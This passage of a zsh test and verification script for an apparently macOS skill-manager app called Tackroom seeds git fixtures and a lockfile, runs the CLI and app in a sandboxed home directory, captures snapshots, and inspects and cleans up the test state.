lock = ["version = 1"]
for folder in sorted(upstream.glob("batch-*")):
    shutil.copytree(folder, store / "skills" / folder.name)
    content = b"SKILL.md\0" + (folder / "SKILL.md").read_bytes() + b"\0"
    digest = "sha256:" + hashlib.sha256(content).hexdigest()
    lock.extend([
        "",
        f"[skills.{json.dumps(folder.name)}]",
        f"source = {json.dumps('git:' + upstream.as_uri())}",
        f"path = {json.dumps(folder.name)}",
        f"commit = {json.dumps(commit)}",
        f"content_hash = {json.dumps(digest)}",
        f"upstream_hash = {json.dumps(digest)}",
        "harnesses = []",
        'installed_at = "2026-01-01T00:00:00Z"',
    ])
(store / "tackroom.lock").write_text("\n".join(lock) + "\n")
PY
            git -C "$store" add .
            git -C "$store" -c user.name=Tackroom -c user.email=fixture@example.test commit -qm "Installed versions"
            if [[ "${1:-}" == --conflict || "${1:-}" == --pack-sync ]]; then
                members=(alpha-skill extra-member)
                if [[ "$1" == --pack-sync ]]; then
                    members=(alpha-skill beta-skill shared-diff member-{01..30})
                fi
                for name in "${members[@]}"; do
                    mkdir -p "$upstream/$name"
                    printf '%s\n' '---' "name: $name" 'description: Pack member' '---' 'From the pack.' > "$upstream/$name/SKILL.md"
                done
            else
                echo 'Clarify the workflow.' >> "$upstream/batch-direct/SKILL.md"
                echo 'Reference: https://example.com/guide' >> "$upstream/batch-caution/SKILL.md"
                echo 'The parameter is called EXAMPLE_TOKEN.' >> "$upstream/batch-individual/SKILL.md"
                printf '%s\n' 'Credential examples' 'The placeholder is SAMPLE_PASSWORD.' 'Keep the sample empty.' > "$upstream/batch-individual/guide.md"
                printf '%s\n' 'Reference: https://example.com/docs' 'See also https://example.org/notes' > "$upstream/batch-individual/links.md"
                if [[ "${1:-}" == --paged ]]; then
                    printf '%s\n' 'Example path: ~/Documents' 'Syntax: fetch()' 'Always use the draft.' 'See child_process documentation.' >> "$upstream/batch-individual/guide.md"
                fi
                echo 'Clarify the workflow.' >> "$upstream/batch-edited/SKILL.md"
                echo 'Local workflow notes.' >> "$store/skills/batch-edited/SKILL.md"
            fi
            git -C "$upstream" add .
            git -C "$upstream" -c user.name=Tackroom -c user.email=fixture@example.test commit -qm "Updated versions"
        )
        ;;

    cli)
        require_seeded
        [[ -x "$CLI_BIN" ]] || { echo "verify-tackroom: missing $CLI_BIN; run ./scripts/check.sh" >&2; exit 1; }
        if [[ "${1:-}" == "--" ]]; then
            shift
        fi
        env TACKROOM_HOME="$HOME_DIR" HOME="$HOME_DIR" CFFIXED_USER_HOME="$HOME_DIR" "$CLI_BIN" "$@"
        ;;

    profile-ui)
        [[ $# -eq 0 || ( $# -eq 1 && "$1" == --motion ) ]] || usage
        require_seeded
        motion=0
        if [[ "${1:-}" == --motion ]]; then motion=1; fi
        profile_tmp="$(mktemp -d "$RESOLVED_VERIFY/profile.XXXXXXXX")"
        trap 'rm -rf "$profile_tmp"' EXIT
        mkdir -p "$profile_tmp/home" "$ARTIFACTS_DIR"
        env TMPDIR="$profile_tmp/" TACKROOM_HOME="$profile_tmp/home" TACKROOM_PROFILE_UI=1 \
            TACKROOM_PROFILE_MOTION="$motion" TACKROOM_PROFILE_CAPTURE="$ARTIFACTS_DIR" nice -n 10 swift test -j 3 --filter InteractionProfileTests
        ;;

    snapshot-scan)
        require_seeded
        [[ $# -eq 1 ]] || usage
        # Hold a real queue lock in the fixture only. The snapshot child has a
        # deadline and its own PID cleanup. Closing this process releases the lock.
        python3 -I - "$HOME_DIR" "$REPO_ROOT/scripts/verify-tackroom.sh" "$1" <<'PYLOCK'
import fcntl, os, pathlib, subprocess, sys
home = pathlib.Path(sys.argv[1])
queue = home / ".tackroom" / "proposals"
if queue.resolve() != queue:
    sys.exit("Refusing a redirected proposal directory")
queue.mkdir(parents=True, exist_ok=True)
fd = os.open(queue, os.O_RDONLY | os.O_DIRECTORY | os.O_NOFOLLOW)
try:
    fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
    sys.exit(subprocess.call([sys.argv[2], "snapshot", sys.argv[3], "--", "-welcomeSeen", "YES"]))
finally:
    os.close(fd)
PYLOCK
        ;;

    app-updates|snapshot)
        if [[ "$cmd" == app-updates ]]; then
            [[ $# == 1 ]] || usage
            APP_BIN="$REPO_ROOT/build/Tackroom.app/Contents/MacOS/Tackroom"
            [[ -x "$APP_BIN" ]] || { echo "Run ./scripts/build-app.sh first" >&2; exit 1; }
            # Inspect the build's own defaults: daily checks on, unattended installs off.
            info="${APP_BIN:h:h}/Info.plist"
            for default in SUEnableAutomaticChecks=true SUAllowsAutomaticUpdates=false; do
                key="${default%%=*}" expected="${default#*=}"
                [[ "$(plutil -extract "$key" raw -expect bool -o - "$info")" == "$expected" ]] || {
                    echo "Expected $key to be $expected in $info" >&2
                    exit 1
                }
            done
            # Scheduling stays off for this launch, so the capture never contacts the update feed.
            set -- "$1" -- -verifyAppUpdates YES -SUEnableAutomaticChecks NO -snapshotWindow settings -welcomeSeen YES
        fi
        require_seeded
        [[ -x "$APP_BIN" ]] || { echo "verify-tackroom: missing $APP_BIN; run ./scripts/check.sh" >&2; exit 1; }
        [[ $# -ge 1 ]] || usage
        out_png="$1"
        shift
        if [[ "${1:-}" == "--" ]]; then
            shift
        fi
        mkdir -p "$(dirname "$out_png")"
        rm -f "$out_png"
        kill_tracked_pid

        trap 'kill_tracked_pid' EXIT INT TERM
        env TACKROOM_HOME="$HOME_DIR" HOME="$HOME_DIR" CFFIXED_USER_HOME="$HOME_DIR" PATH="$HOME_DIR/.local/bin:$PATH" "$APP_BIN" -snapshot "$out_png" "$@" >/dev/null 2>&1 &
        app_pid=$!
        echo "$app_pid" > "$PID_FILE"

        prev_size=-1
        stable=0
        deadline=$(( SECONDS + 30 ))
        if [[ " $* " == *" -snapshotWindow packSynced "* ]]; then
            deadline=$(( SECONDS + 200 ))
        fi
        while (( SECONDS < deadline )); do
            if [[ -f "$out_png" ]]; then
                size="$(stat -f %z "$out_png" 2>/dev/null || echo 0)"
                if (( size > 1000 )); then
                    if (( size == prev_size )); then
                        (( stable += 1 ))
                        if (( stable >= 1 )); then
                            break
                        fi
                    else
                        stable=0
                    fi
                fi
                prev_size="$size"
            fi
            if ! kill -0 "$app_pid" 2>/dev/null; then
                break
            fi
            sleep 0.5
        done

        kill_tracked_pid
        trap - EXIT INT TERM

        if [[ ! -s "$out_png" ]]; then
            echo "verify-tackroom: snapshot failed; no image written to $out_png" >&2
            exit 1
        fi
        echo "snapshot: $out_png ($(stat -f %z "$out_png") bytes)"
        sips -g pixelWidth -g pixelHeight "$out_png"
        ;;

    spotlight-frames)
        require_seeded
        [[ -x "$APP_BIN" ]] || { echo "verify-tackroom: missing $APP_BIN; run ./scripts/check.sh" >&2; exit 1; }
        [[ $# -ge 1 ]] || usage
        frames_dir="${1:a}"
        shift
        if [[ "${1:-}" == "--" ]]; then
            shift
        fi
        mkdir -p "$(dirname "$frames_dir")"
        mkdir "$frames_dir"
        kill_tracked_pid

        trap 'kill_tracked_pid' EXIT INT TERM
        env TACKROOM_HOME="$HOME_DIR" HOME="$HOME_DIR" CFFIXED_USER_HOME="$HOME_DIR" PATH="$HOME_DIR/.local/bin:$PATH" \
            "$APP_BIN" -welcomeSeen YES "$@" -spotlightFrames "$frames_dir" >"$frames_dir/app.log" 2>&1 &
        app_pid=$!
        echo "$app_pid" > "$PID_FILE"

        deadline=$(( SECONDS + 60 ))
        while kill -0 "$app_pid" 2>/dev/null && (( SECONDS < deadline )); do
            sleep 0.5
        done
        if kill -0 "$app_pid" 2>/dev/null; then
            echo "verify-tackroom: spotlight recording timed out ($frames_dir/app.log)" >&2
            exit 1
        fi
        if ! wait "$app_pid" || [[ ! -s "$frames_dir/f0000.png" || ! -s "$frames_dir/times.txt" ]]; then
            echo "verify-tackroom: spotlight recording failed ($frames_dir/app.log)" >&2
            exit 1
        fi
        sips -g pixelWidth -g pixelHeight "$frames_dir/f0000.png"
        echo "spotlight frames: $frames_dir"
        ;;

    inspect)
        require_seeded
        echo "=== STORE GIT LOG ==="
        if [[ -d "$HOME_DIR/.tackroom/store/.git" ]]; then
            git -C "$HOME_DIR/.tackroom/store" log -n 10 --oneline
        else
            echo "(no store git repo)"
        fi
        echo "=== LOCKFILE ==="
        if [[ -f "$HOME_DIR/.tackroom/store/tackroom.lock" ]]; then
            cat "$HOME_DIR/.tackroom/store/tackroom.lock"
        else
            echo "(no tackroom.lock)"
        fi
        echo "=== PROPOSALS ==="
        if [[ -d "$HOME_DIR/.tackroom/proposals" ]]; then
            ls -1 "$HOME_DIR/.tackroom/proposals"
            for f in "$HOME_DIR/.tackroom/proposals"/*.json(N); do
                echo "--- $f ---"
                cat "$f"
            done
        else
            echo "(no proposals dir)"
        fi
        echo "=== AGENT SKILL ENTRIES ==="
        for dir in "$HOME_DIR/.claude/skills" "$HOME_DIR/.codex/skills" "$HOME_DIR/.dsh/skills" "$HOME_DIR/.agents/skills" "$PROJECT_DIR/.claude/skills" "$PROJECT_DIR/.agents/skills"; do
            echo "[$dir]"
            if [[ -d "$dir" ]]; then
                ls -la "$dir"
            else
                echo "(missing)"
            fi
        done
        echo "=== TRASH ==="
        if [[ -d "$HOME_DIR/.Trash" ]]; then
            ls -la "$HOME_DIR/.Trash"
        else
            echo "(empty)"
        fi
        ;;

    cleanup)
        kill_tracked_pid
        rm -rf "$HOME_DIR" "$FIXTURES_DIR" "$PROJECT_DIR" "$PID_FILE"
        echo "cleaned: $HOME_DIR, $FIXTURES_DIR, $PROJECT_DIR"
        echo "preserved artifacts: $ARTIFACTS_DIR"
        ;;

    *)
        usage
        ;;
esac
